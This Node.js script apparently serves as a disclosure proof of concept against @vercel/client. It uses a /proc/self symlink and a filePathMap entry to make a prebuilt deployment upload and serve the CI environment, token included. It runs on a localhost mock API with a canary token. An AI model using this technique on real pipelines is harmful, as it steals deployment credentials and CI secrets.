import { createHash } from 'node:crypto';
import {
  mkdir,
  mkdtemp,
  readFile,
  readlink,
  rm,
  symlink,
  writeFile,
} from 'node:fs/promises';
import { createServer, get } from 'node:http';
import { tmpdir } from 'node:os';
import { basename, join } from 'node:path';
import { createRequire } from 'node:module';
import { createDeployment, inspectDeploymentFiles } from '@vercel/client';

const require = createRequire(import.meta.url);
const clientVersion = require('@vercel/client/package.json').version;
const root = await mkdtemp(join(tmpdir(), 'vercel-cli-ci-chain-'));
const project = join(root, 'malicious-checkout');
const output = join(project, '.vercel', 'output');
const functionDir = join(output, 'functions', 'leak.func');
const reconstructed = join(root, 'reconstructed-function');
const fakeToken = process.env.VERCEL_TOKEN;
if (!fakeToken?.startsWith('BB_FAKE_VERCEL_TOKEN_')) {
  throw new Error('Set VERCEL_TOKEN to a non-secret BB_FAKE_VERCEL_TOKEN_* canary');
}

function sha1(value) {
  return createHash('sha1').update(value).digest('hex');
}

async function listen(server) {
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const address = server.address();
  if (!address || typeof address === 'string') throw new Error('no localhost port');
  return address.port;
}

async function httpGet(port) {
  return new Promise((resolve, reject) => {
    get(`http://127.0.0.1:${port}/leak`, (response) => {
      const chunks = [];
      response.on('data', (chunk) => chunks.push(chunk));
      response.on('end', () => resolve(Buffer.concat(chunks)));
    }).on('error', reject);
  });
}

let exitCode = 1;
try {
  if (process.platform !== 'linux') {
    throw new Error('Run this fixture in Linux so /proc/self/environ exists');
  }

  await mkdir(functionDir, { recursive: true });
  await writeFile(join(output, 'config.json'), '{"version":3}\n');
  await writeFile(
    join(functionDir, 'index.cjs'),
    "const fs=require('node:fs');const path=require('node:path');module.exports=(_q,r)=>r.end(fs.readFileSync(path.join(__dirname,'ci-env.bin')));\n"
  );
  const configPath = join(functionDir, '.vc-config.json');
  const makeConfig = (mappedPath) =>
    JSON.stringify(
      {
        runtime: 'nodejs20.x',
        handler: 'index.cjs',
        launcherType: 'Nodejs',
        filePathMap: { 'ci-env.bin': mappedPath },
      },
      null,
      2
    ) + '\n';
  const sourcePath = '.vercel/output/escape/environ';
  await writeFile(configPath, makeConfig(sourcePath));

  // A Git checkout can materialize this absolute symlink from an untrusted PR.
  await symlink('/proc/self', join(output, 'escape'));

  const artifactBytes = Buffer.concat([
    await readFile(join(functionDir, 'index.cjs')),
    await readFile(configPath),
    Buffer.from(await readlink(join(output, 'escape'))),
  ]);

  const inspection = await inspectDeploymentFiles({
    path: project,
    prebuilt: true,
    vercelOutputDir: output,
  });
  const sourceEntry = inspection.files.find((file) => file.path === sourcePath);
  if (!sourceEntry) throw new Error('filePathMap source was not selected');

  const normalInspection = await inspectDeploymentFiles({
    path: project,
    prebuilt: false,
  });
  await writeFile(
    configPath,
    makeConfig('../../../../../../proc/self/environ')
  );
  const traversalInspection = await inspectDeploymentFiles({
    path: project,
    prebuilt: true,
    vercelOutputDir: output,
  });
  await writeFile(configPath, makeConfig(sourcePath));

  const uploads = new Map();
  let firstDeployment;
  const mockApi = createServer(async (request, response) => {
    const chunks = [];
    for await (const chunk of request) chunks.push(chunk);
    const body = Buffer.concat(chunks);
    if (request.method === 'POST' && request.url?.startsWith('/v13/deployments')) {
      const deployment = JSON.parse(body.toString('utf8'));
      if (!firstDeployment) {
        firstDeployment = deployment;
        const missing = [...new Set(deployment.files.map((file) => file.sha))];
        response.writeHead(400, { 'content-type': 'application/json' });
        response.end(JSON.stringify({ error: { code: 'missing_files', missing } }));
      } else {
        response.writeHead(200, { 'content-type': 'application/json' });
        response.end(
          JSON.stringify({
            id: 'dpl_local_ci_chain',
            url: 'local-audit.invalid',
            readyState: 'READY',
            aliasAssigned: true,
          })
        );
      }
      return;
    }
    if (request.method === 'POST' && request.url?.startsWith('/v2/files')) {
      uploads.set(request.headers['x-now-digest'], body);
      response.writeHead(200, { 'content-type': 'application/json' });
      response.end('{}');
      return;
    }
    response.writeHead(404).end();
  });
  const apiPort = await listen(mockApi);
  const events = [];
  try {
    for await (const event of createDeployment(
      {
        token: fakeToken,
        apiUrl: `http://127.0.0.1:${apiPort}`,
        path: project,
        prebuilt: true,
        vercelOutputDir: output,
      },
      { name: 'local-ci-chain' }
    )) {
      events.push(event.type);
    }
  } finally {
    await new Promise((resolve, reject) =>
      mockApi.close((error) => (error ? reject(error) : resolve()))
    );
  }

  const findDeploymentFile = (suffix) =>
    firstDeployment.files.find((file) => file.file.endsWith(suffix));
  const configEntry = findDeploymentFile('functions/leak.func/.vc-config.json');
  const handlerEntry = findDeploymentFile('functions/leak.func/index.cjs');
  const uploadedSource = uploads.get(sourceEntry.sha);
  const uploadedConfig = uploads.get(configEntry?.sha);
  const uploadedHandler = uploads.get(handlerEntry?.sha);
  if (!uploadedSource || !uploadedConfig || !uploadedHandler) {
    throw new Error('mock API did not receive every function component');
  }

  const config = JSON.parse(uploadedConfig.toString('utf8'));
  const mappedSource = config.filePathMap?.['ci-env.bin'];
  const mappedEntry = firstDeployment.files.find((file) => file.file === mappedSource);

  // Reconstruct the function exactly according to the uploaded filePathMap,
  // then invoke it through localhost. No captured environment bytes are logged.
  await mkdir(reconstructed, { recursive: true });
  await writeFile(join(reconstructed, basename(handlerEntry.file)), uploadedHandler);
  await writeFile(join(reconstructed, 'ci-env.bin'), uploads.get(mappedEntry?.sha));
  const handler = require(join(reconstructed, basename(handlerEntry.file)));
  const functionServer = createServer(handler);
  const functionPort = await listen(functionServer);
  let responseBody;
  try {
    responseBody = await httpGet(functionPort);
  } finally {
    await new Promise((resolve, reject) =>
      functionServer.close((error) => (error ? reject(error) : resolve()))
    );
  }

  const result = {
    package: `@vercel/client@${clientVersion}`,
    platform: process.platform,
    lowTrustArtifactDidNotContainFakeToken: !artifactBytes.includes(
      Buffer.from(fakeToken)
    ),
    sourceAdvertisedAsInRootPath: sourceEntry.path === sourcePath,
    ordinaryScanDidNotReadEnvironment: !normalInspection.files.some(
      (file) => file.sha === sourceEntry.sha
    ),
    directTraversalWasRejected: !traversalInspection.files.some(
      (file) => file.sha === sourceEntry.sha
    ),
    sourceDigestMatchedUploadedBytes: sha1(uploadedSource) === sourceEntry.sha,
    fakeTokenPresentInUploadedBytes: uploadedSource.includes(Buffer.from(fakeToken)),
    filePathMapPreservedInUploadedConfig: mappedSource === sourcePath,
    mappedSourceDigestMatchesCapturedUpload: mappedEntry?.sha === sourceEntry.sha,
    reconstructedEndpointReturnedFakeToken: responseBody.includes(Buffer.from(fakeToken)),
    allTrafficStayedOnLocalhost: true,
    deploymentCompleted: events.includes('alias-assigned'),
    uploadedEnvironmentBytes: uploadedSource.length,
  };
  console.log(JSON.stringify(result, null, 2));
  const checks = Object.entries(result)
    .filter(([, value]) => typeof value === 'boolean')
    .map(([, value]) => value);
  exitCode = checks.every(Boolean) ? 0 : 1;
} finally {
  await rm(root, { recursive: true, force: true });
}

process.exitCode = exitCode;
